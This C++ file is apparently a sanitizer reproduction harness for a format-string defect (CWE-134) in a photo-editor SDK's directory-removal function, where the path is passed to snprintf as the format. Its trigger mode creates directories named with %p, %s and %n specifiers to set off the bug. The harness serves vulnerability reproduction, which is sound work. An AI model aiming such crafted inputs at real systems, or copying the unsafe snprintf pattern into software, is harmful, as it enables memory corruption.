/* Reproduction driver for photos HmcRemoveDirTree format-string defect (CWE-134).
 *
 * Case: photos_imageeditor_format_string
 * Defect: applications/standard/photos imageEditor/common/src/main/cpp/sdk/src/Base/file/HmcDir.cpp
 *   L85: strncpy(dir_name, dir_path.c_str(), ...);       // caller path copied in
 *   L86: strncat(dir_name, "/%s", ...);                   // then "/%s" appended
 *   L96: snprintf(absolutePath, sizeof(absolutePath), dir_name, dirEntry->d_name);
 *        -> any '%' in dir_path is parsed as a conversion specifier; the only
 *           variadic argument is d_name.
 *
 * Same file as tools/harness/repro/photos_fmt/harness.cpp: extracted.inc is the
 * verbatim function (L78-114, gitcode 7.0 == master, byte-identical); shim.h
 * provides STRING/INT32/HMC_*/LOGW stand-ins.
 * Build: bash tools/harness/repro/photos_fmt/build.sh [control]
 */
/* Equivalent ASan harness for photos HmcRemoveDirTree format-string defect (CWE-134).
 *
 * Case: photos_imageeditor_format_string
 * Defect: .../imageEditor/common/src/main/cpp/sdk/src/Base/file/HmcDir.cpp
 *   L85: strncpy(dir_name, dir_path.c_str(), ...);          // caller path copied in
 *   L86: strncat(dir_name, "/%s", ...);                      // then a %s appended
 *   L96: snprintf(absolutePath, sizeof(absolutePath), dir_name, dirEntry->d_name);
 *        ^ dir_name is built from dir_path, so any '%' in the path is parsed as
 *          a conversion specifier; the only variadic argument is d_name.
 *
 * The harness compiles HmcRemoveDirTree verbatim and calls it with directory
 * names that contain format specifiers:
 *   ./repro control    plain name          -> deletes tree, returns 0
 *   ./repro trigger    names with %p / %s / %n -> path is re-interpreted
 */
#include "shim.h"
#include "extracted.inc"

#include <fcntl.h>
#include <vector>

static void write_file(const std::string& p)
{
    int fd = open(p.c_str(), O_CREAT | O_WRONLY, 0644);
    if (fd >= 0) {
        ssize_t n = write(fd, "x", 1);
        (void)n;
        close(fd);
    }
}

static bool exists(const std::string& p)
{
    struct stat st;
    return stat(p.c_str(), &st) == 0;
}

static int run_one(const std::string& root, const std::string& dirname)
{
    std::string d = root + "/" + dirname;
    mkdir(d.c_str(), 0755);
    write_file(d + "/file1");
    mkdir((d + "/sub").c_str(), 0755);
    write_file(d + "/sub/file2");
    fprintf(stderr, "[run] HmcRemoveDirTree('%s')\n", d.c_str());
    fflush(stderr);
    int rc = HmcRemoveDirTree(d);
    fprintf(stderr, "[run] rc=%d, dir_still_exists=%d\n", rc, exists(d) ? 1 : 0);
    fflush(stderr);
    return rc;
}

int main(int argc, char** argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    char root[256];
    snprintf(root, sizeof(root), "/tmp/wt_photos_fmt_%d", (int)getpid());
    mkdir(root, 0755);

    if (control) {
        int rc = run_one(root, "plain_dir");
        fprintf(stderr, "[run] control expect rc=0 and dir removed: rc=%d\n", rc);
    } else {
        fprintf(stderr, "== trigger 1: directory name 'd_%%p' ==\n");
        run_one(root, "d_%p");
        fprintf(stderr, "== trigger 2: directory name 'd_%%s' ==\n");
        run_one(root, "d_%s");
        fprintf(stderr, "== trigger 3: directory name 'd_%%n' ==\n");
        run_one(root, "d_%n");
    }

    /* leave the scratch dir for inspection; it is under /tmp */
    return 0;
}
